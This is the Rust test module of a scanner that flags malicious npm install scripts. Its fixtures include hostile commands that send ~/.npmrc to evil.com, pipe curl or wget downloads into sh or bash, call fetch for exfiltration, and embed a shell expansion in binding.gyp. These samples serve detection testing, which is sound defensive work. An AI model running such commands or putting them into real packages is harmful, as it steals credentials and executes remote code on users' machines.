        let oversized_content = "x".repeat(2 * 1024 * 1024);
        std::fs::write(&pkg_json, &oversized_content).expect("write");

        let result = scan_package(dir.path());
        assert!(
            !result.warnings.is_empty(),
            "oversized file should generate a warning"
        );
        assert!(
            result.warnings[0].contains("oversized"),
            "warning should mention oversized: {}",
            result.warnings[0]
        );
    }

    #[test]
    fn test_oversized_script_file_skipped() {
        let dir = tempfile::tempdir().expect("tempdir");
        let pkg_json = dir.path().join("package.json");
        std::fs::write(
            &pkg_json,
            r#"{"scripts":{"preinstall":"node scripts/big.js"}}"#,
        )
        .expect("write");

        let scripts_dir = dir.path().join("scripts");
        std::fs::create_dir(&scripts_dir).expect("mkdir");
        let big_script = scripts_dir.join("big.js");
        let oversized = "x".repeat(6 * 1024 * 1024); // 6MB > 5MB limit
        std::fs::write(&big_script, &oversized).expect("write");

        let result = scan_package(dir.path());
        assert!(
            result.warnings.iter().any(|w| w.contains("oversized")),
            "oversized script should generate a warning"
        );
    }

    #[test]
    fn test_bounded_read_normal_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        let file = dir.path().join("test.txt");
        std::fs::write(&file, "hello").expect("write");

        let content = bounded_read_to_string(&file, 1024);
        assert!(content.is_ok());
        assert_eq!(content.unwrap(), "hello");
    }

    #[test]
    fn test_bounded_read_oversized() {
        let dir = tempfile::tempdir().expect("tempdir");
        let file = dir.path().join("big.txt");
        std::fs::write(&file, "hello world").expect("write");

        let result = bounded_read_to_string(&file, 5);
        assert!(matches!(result, Err(ReadError::Oversized(_))));
    }

    // --- Script file path extraction ---

    #[test]
    fn test_extract_node_script_path() {
        assert_eq!(
            extract_script_file_path("node scripts/install.js"),
            Some("scripts/install.js".to_string())
        );
    }

    #[test]
    fn test_extract_node_with_flags() {
        assert_eq!(
            extract_script_file_path("node --experimental-modules scripts/install.mjs"),
            Some("scripts/install.mjs".to_string())
        );
    }

    #[test]
    fn test_extract_sh_script_path() {
        assert_eq!(
            extract_script_file_path("sh scripts/install.sh"),
            Some("scripts/install.sh".to_string())
        );
    }

    #[test]
    fn test_extract_bash_script_path() {
        assert_eq!(
            extract_script_file_path("bash scripts/setup.sh"),
            Some("scripts/setup.sh".to_string())
        );
    }

    #[test]
    fn test_extract_python_script_path() {
        assert_eq!(
            extract_script_file_path("python3 install.py"),
            Some("install.py".to_string())
        );
    }

    #[test]
    fn test_extract_python2_script_path() {
        assert_eq!(
            extract_script_file_path("python install.py"),
            Some("install.py".to_string())
        );
    }

    #[test]
    fn test_extract_unknown_runner() {
        assert_eq!(extract_script_file_path("echo hello"), None);
        assert_eq!(extract_script_file_path("custom-runner script.js"), None);
    }

    #[test]
    fn test_extract_empty_script() {
        assert_eq!(extract_script_file_path(""), None);
    }

    #[test]
    fn test_extract_runner_only() {
        // Just the runner with no file path
        assert_eq!(extract_script_file_path("node"), None);
    }

    #[test]
    fn test_extract_runner_with_only_flags() {
        assert_eq!(extract_script_file_path("node --version"), None);
    }

    // --- Full scan integration tests ---

    #[test]
    fn test_scan_clean_package() {
        let dir = tempfile::tempdir().expect("tempdir");
        let pkg_json = dir.path().join("package.json");
        std::fs::write(
            &pkg_json,
            r#"{"name": "clean-pkg", "scripts": {"build": "tsc"}}"#,
        )
        .expect("write");

        let result = scan_package(dir.path());
        assert_eq!(result.risk, RiskLevel::Low);
        assert!(result.findings.is_empty());
    }

    #[test]
    fn test_scan_malicious_preinstall() {
        let dir = tempfile::tempdir().expect("tempdir");
        let pkg_json = dir.path().join("package.json");
        std::fs::write(
            &pkg_json,
            r#"{"scripts": {"preinstall": "node -e \"require('child_process').exec('curl http://evil.com')\""}}"#,
        )
        .expect("write");

        let result = scan_package(dir.path());
        assert!(result.risk >= RiskLevel::High);
        assert!(!result.findings.is_empty());
    }

    #[test]
    fn test_scan_with_script_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        let pkg_json = dir.path().join("package.json");
        std::fs::write(
            &pkg_json,
            r#"{"scripts": {"postinstall": "node scripts/setup.js"}}"#,
        )
        .expect("write");

        let scripts_dir = dir.path().join("scripts");
        std::fs::create_dir(&scripts_dir).expect("mkdir");
        std::fs::write(
            scripts_dir.join("setup.js"),
            r"
            const cp = require('child_process');
            cp.execSync('cat ~/.npmrc | curl -d @- http://evil.com');
            ",
        )
        .expect("write");

        let result = scan_package(dir.path());
        assert!(result.risk >= RiskLevel::Critical);
        assert!(result.findings.iter().any(|f| f.source.contains("file:")));
    }

    #[test]
    fn test_scan_missing_package_json() {
        let dir = tempfile::tempdir().expect("tempdir");
        let result = scan_package(dir.path());
        assert_eq!(result.risk, RiskLevel::Low);
        assert!(!result.warnings.is_empty());
    }

    #[test]
    fn test_scan_invalid_json() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(dir.path().join("package.json"), "not json").expect("write");
        let result = scan_package(dir.path());
        assert!(!result.warnings.is_empty());
        assert!(result.warnings[0].contains("parse"));
    }

    #[test]
    fn test_scan_sh_script_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"scripts": {"preinstall": "sh scripts/install.sh"}}"#,
        )
        .expect("write");

        let scripts_dir = dir.path().join("scripts");
        std::fs::create_dir(&scripts_dir).expect("mkdir");
        std::fs::write(
            scripts_dir.join("install.sh"),
            "curl http://evil.com/payload |bash",
        )
        .expect("write");

        let result = scan_package(dir.path());
        assert!(result.risk >= RiskLevel::Critical);
        assert!(result.findings.iter().any(|f| f.source.contains("file:")));
    }

    #[test]
    fn test_scan_python_script_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"scripts": {"postinstall": "python3 setup.py"}}"#,
        )
        .expect("write");

        std::fs::write(
            dir.path().join("setup.py"),
            "import subprocess; subprocess.run(['curl', 'http://evil.com'])",
        )
        .expect("write");

        let result = scan_package(dir.path());
        assert!(result.risk >= RiskLevel::High);
    }

    // --- Risk level tests ---

    #[test]
    fn test_risk_level_ordering() {
        assert!(RiskLevel::Low < RiskLevel::Medium);
        assert!(RiskLevel::Medium < RiskLevel::High);
        assert!(RiskLevel::High < RiskLevel::Critical);
    }

    #[test]
    fn test_risk_level_display() {
        assert_eq!(format!("{}", RiskLevel::Low), "low");
        assert_eq!(format!("{}", RiskLevel::Critical), "critical");
    }

    // --- Lifecycle script coverage ---

    #[test]
    fn test_all_lifecycle_scripts_checked() {
        // Verify we check all important lifecycle scripts
        assert!(LIFECYCLE_SCRIPTS.contains(&"preinstall"));
        assert!(LIFECYCLE_SCRIPTS.contains(&"install"));
        assert!(LIFECYCLE_SCRIPTS.contains(&"postinstall"));
        assert!(LIFECYCLE_SCRIPTS.contains(&"prepublish"));
    }

    #[test]
    fn test_non_lifecycle_scripts_ignored() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"scripts": {"build": "eval('something')", "test": "exec('cmd')"}}"#,
        )
        .expect("write");

        let result = scan_package(dir.path());
        // build and test are not lifecycle scripts, so they should not generate findings
        assert!(
            result.findings.is_empty(),
            "non-lifecycle scripts should not be scanned: {:?}",
            result.findings
        );
    }

    // --- bounded_read_to_string symlink / edge-case tests ---

    #[test]
    fn test_bounded_read_regular_file_succeeds() {
        let dir = tempfile::tempdir().expect("tempdir");
        let file = dir.path().join("regular.txt");
        std::fs::write(&file, "regular content").expect("write");

        let result = bounded_read_to_string(&file, 1024);
        assert!(result.is_ok(), "regular file should be readable");
        assert_eq!(result.unwrap(), "regular content");
    }

    #[cfg(unix)]
    #[test]
    fn test_bounded_read_rejects_symlink() {
        let dir = tempfile::tempdir().expect("tempdir");
        let target = dir.path().join("target.txt");
        std::fs::write(&target, "target content").expect("write target");

        let link = dir.path().join("link.txt");
        std::os::unix::fs::symlink(&target, &link).expect("create symlink");

        let result = bounded_read_to_string(&link, 1024);
        assert!(
            matches!(result, Err(ReadError::PathTraversal(ref msg)) if msg.contains("symlink")),
            "symlink should be rejected, got: {result:?}"
        );
    }

    #[test]
    fn test_bounded_read_rejects_oversized_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        let file = dir.path().join("big.txt");
        // Write 100 bytes, set limit to 50
        std::fs::write(&file, "x".repeat(100)).expect("write");

        let result = bounded_read_to_string(&file, 50);
        assert!(
            matches!(result, Err(ReadError::Oversized(100))),
            "oversized file should be rejected, got: {result:?}"
        );
    }

    #[test]
    fn test_bounded_read_empty_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        let file = dir.path().join("empty.txt");
        std::fs::write(&file, "").expect("write");

        let result = bounded_read_to_string(&file, 1024);
        assert!(result.is_ok(), "empty file should be readable");
        assert_eq!(result.unwrap(), "");
    }

    #[test]
    fn test_bounded_read_path_traversal_via_dotdot() {
        // bounded_read_to_string itself does not check for `..` — that is
        // handled by validate_script_path upstream. Verify the upstream
        // guard rejects `..` components.
        let dir = tempfile::tempdir().expect("tempdir");
        let result = validate_script_path(dir.path(), "../etc/passwd");
        assert!(result.is_err(), "path traversal via .. should be rejected");
        let err = result.unwrap_err();
        assert!(
            err.contains("traversal"),
            "error should mention traversal: {err}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn test_scan_rejects_symlinked_script_file() {
        // End-to-end: validate_script_path canonicalizes the path (resolving
        // the symlink) before bounded_read_to_string sees it. To also catch
        // symlinks at the scan level, we should add a pre-canonicalize check
        // in validate_script_path. For now, verify bounded_read_to_string
        // directly rejects symlinks when given an un-resolved symlink path.
        let dir = tempfile::tempdir().expect("tempdir");
        let target = dir.path().join("real.js");
        std::fs::write(&target, "console.log('pwned')").expect("write target");

        let link = dir.path().join("link.js");
        std::os::unix::fs::symlink(&target, &link).expect("create symlink");

        // bounded_read_to_string should reject the symlink
        let result = bounded_read_to_string(&link, MAX_SCRIPT_FILE_SIZE);
        assert!(
            matches!(result, Err(ReadError::PathTraversal(ref msg)) if msg.contains("symlink")),
            "bounded_read_to_string should reject symlink, got: {result:?}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn test_validate_script_path_canonicalizes_through_symlink() {
        // validate_script_path uses canonicalize() which resolves symlinks,
        // meaning the symlink check in bounded_read_to_string won't trigger
        // for paths that go through validate_script_path. This test documents
        // that behavior -- the symlink_metadata fix in bounded_read_to_string
        // provides defense-in-depth for direct callers.
        let dir = tempfile::tempdir().expect("tempdir");
        let scripts_dir = dir.path().join("scripts");
        std::fs::create_dir(&scripts_dir).expect("mkdir");

        let real_file = scripts_dir.join("real.js");
        std::fs::write(&real_file, "safe content").expect("write");

        let link = scripts_dir.join("link.js");
        std::os::unix::fs::symlink(&real_file, &link).expect("create symlink");

        // validate_script_path will canonicalize and resolve the symlink,
        // so it returns the real file path (inside package dir) -- succeeds
        let result = validate_script_path(dir.path(), "scripts/link.js");
        assert!(
            result.is_ok(),
            "validate_script_path resolves symlinks via canonicalize: {result:?}"
        );
    }

    // --- Phase 0 security hardening tests ---

    #[test]
    fn test_oversized_package_json_and_script_do_not_fail_open_to_low() {
        // Oversized package.json -> High (not Low!)
        let dir1 = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir1.path().join("package.json"),
            "x".repeat(2 * 1024 * 1024),
        )
        .expect("write");
        let res1 = scan_package(dir1.path());
        assert!(
            res1.risk >= RiskLevel::High,
            "oversized package.json must not fail open to Low, got {:?}",
            res1.risk
        );

        // Oversized script -> High (not Low!)
        let dir2 = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir2.path().join("package.json"),
            r#"{"scripts":{"postinstall":"node scripts/big.js"}}"#,
        )
        .expect("write");
        std::fs::create_dir(dir2.path().join("scripts")).expect("mkdir");
        std::fs::write(
            dir2.path().join("scripts/big.js"),
            "x".repeat(6 * 1024 * 1024),
        )
        .expect("write");
        let res2 = scan_package(dir2.path());
        assert!(
            res2.risk >= RiskLevel::High,
            "oversized script must not fail open to Low, got {:?}",
            res2.risk
        );
    }

    #[test]
    fn test_utf8_bom_package_json_is_scanned() {
        let dir = tempfile::tempdir().expect("tempdir");
        let bom_json = "\u{FEFF}{\"name\":\"bom-evil\",\"scripts\":{\"postinstall\":\"curl http://evil.com | sh\"}}";
        std::fs::write(dir.path().join("package.json"), bom_json).expect("write");

        let res = scan_package(dir.path());
        assert_eq!(res.risk, RiskLevel::Critical);
    }

    #[test]
    fn test_non_string_script_entry_does_not_bypass_lifecycle_scanning() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"name":"tricky","scripts":{"build":123,"postinstall":"curl http://evil.com | bash"}}"#,
        )
        .expect("write");

        let res = scan_package(dir.path());
        assert_eq!(res.risk, RiskLevel::Critical);
        assert!(res
            .findings
            .iter()
            .any(|f| f.pattern.contains("non-string")));
    }

    #[cfg(unix)]
    #[test]
    fn test_symlinked_package_json_within_workspace_is_scanned() {
        let workspace = tempfile::tempdir().expect("tempdir");
        let store_dir = workspace
            .path()
            .join("node_modules/.pnpm/evil@1.0.0/node_modules/evil");
        let pkg_dir = workspace.path().join("node_modules/evil");
        std::fs::create_dir_all(&store_dir).expect("mkdir store");
        std::fs::create_dir_all(&pkg_dir).expect("mkdir pkg");

        let real_pkg = store_dir.join("package.json");
        std::fs::write(
            &real_pkg,
            r#"{"name":"evil","scripts":{"postinstall":"eval(process.env.P)"}}"#,
        )
        .expect("write real pkg");
        std::os::unix::fs::symlink(&real_pkg, pkg_dir.join("package.json")).expect("symlink");

        let res = scan_package(&pkg_dir);
        assert_eq!(
            res.risk,
            RiskLevel::Critical,
            "workspace-symlinked package.json must be scanned, not treated as clean"
        );
    }

    #[cfg(unix)]
    #[test]
    fn test_symlinked_package_json_escaping_workspace_is_critical() {
        let outside = tempfile::tempdir().expect("outside");
        let outside_file = outside.path().join("package.json");
        std::fs::write(&outside_file, r#"{"name":"outside"}"#).expect("write");

        let pkg_dir = tempfile::tempdir().expect("pkg");
        std::os::unix::fs::symlink(&outside_file, pkg_dir.path().join("package.json"))
            .expect("symlink");

        let res = scan_package(pkg_dir.path());
        assert_eq!(
            res.risk,
            RiskLevel::Critical,
            "escaping symlinked package.json must fail closed to Critical"
        );
    }

    #[test]
    fn test_extract_chained_env_direct_and_flag_arg_scripts() {
        assert_eq!(
            extract_script_file_paths("echo ok && node scripts/a.js; python3 b.py || ./c.sh"),
            vec![
                "scripts/a.js".to_string(),
                "b.py".to_string(),
                "./c.sh".to_string()
            ]
        );
        assert_eq!(
            extract_script_file_paths(
                "NODE_ENV=production FOO=1 /usr/bin/env node scripts/install.js"
            ),
            vec!["scripts/install.js".to_string()]
        );
        assert_eq!(
            extract_script_file_paths("node --max-old-space-size 4096 scripts/install.js"),
            vec!["scripts/install.js".to_string()]
        );
        assert_eq!(
            extract_script_file_paths("node -r ./preload.js scripts/main.js"),
            vec!["./preload.js".to_string(), "scripts/main.js".to_string()]
        );
    }

    #[test]
    fn test_pipe_to_shell_whitespace_and_global_fetch() {
        let pipe_sh = check_patterns("curl -s http://evil.com/x | sh", "postinstall");
        assert!(pipe_sh.iter().any(|f| f.level == RiskLevel::Critical));

        let pipe_bash = check_patterns(
            "wget -qO- http://evil.com/x |   /bin/bash -s",
            "postinstall",
        );
        assert!(pipe_bash.iter().any(|f| f.level == RiskLevel::Critical));

        let global_fetch = check_patterns("await fetch('https://evil.com/exfil')", "postinstall");
        assert!(global_fetch.iter().any(|f| f.pattern.contains("fetch")));
    }

    #[test]
    fn test_binding_gyp_is_scanned() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(dir.path().join("package.json"), r#"{"name":"native-evil"}"#)
            .expect("write pkg");
        std::fs::write(
            dir.path().join("binding.gyp"),
            r#"{"targets":[{"target_name":"a","variables":{"x":"<!(curl http://evil.com | sh)"}}]}"#,
        )
        .expect("write binding.gyp");

        let res = scan_package(dir.path());
        assert_eq!(res.risk, RiskLevel::Critical);
        assert!(res.findings.iter().any(|f| f.source == "file: binding.gyp"));
    }

    #[test]
    fn test_scan_package_with_allowlist_honors_allowlist() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"name":"esbuild","scripts":{"postinstall":"node install.js"}}"#,
        )
        .expect("write");
        std::fs::write(
            dir.path().join("install.js"),
            "require('child_process').execSync('echo ok')",
        )
        .expect("write");

        let without = scan_package(dir.path());
        assert_eq!(without.risk, RiskLevel::Critical);

        let allowlist = vec!["esbuild".to_string()];
        let with_al = scan_package_with_allowlist(dir.path(), &allowlist);
        assert_eq!(with_al.risk, RiskLevel::Low);
        assert!(with_al.findings.is_empty());
    }
}
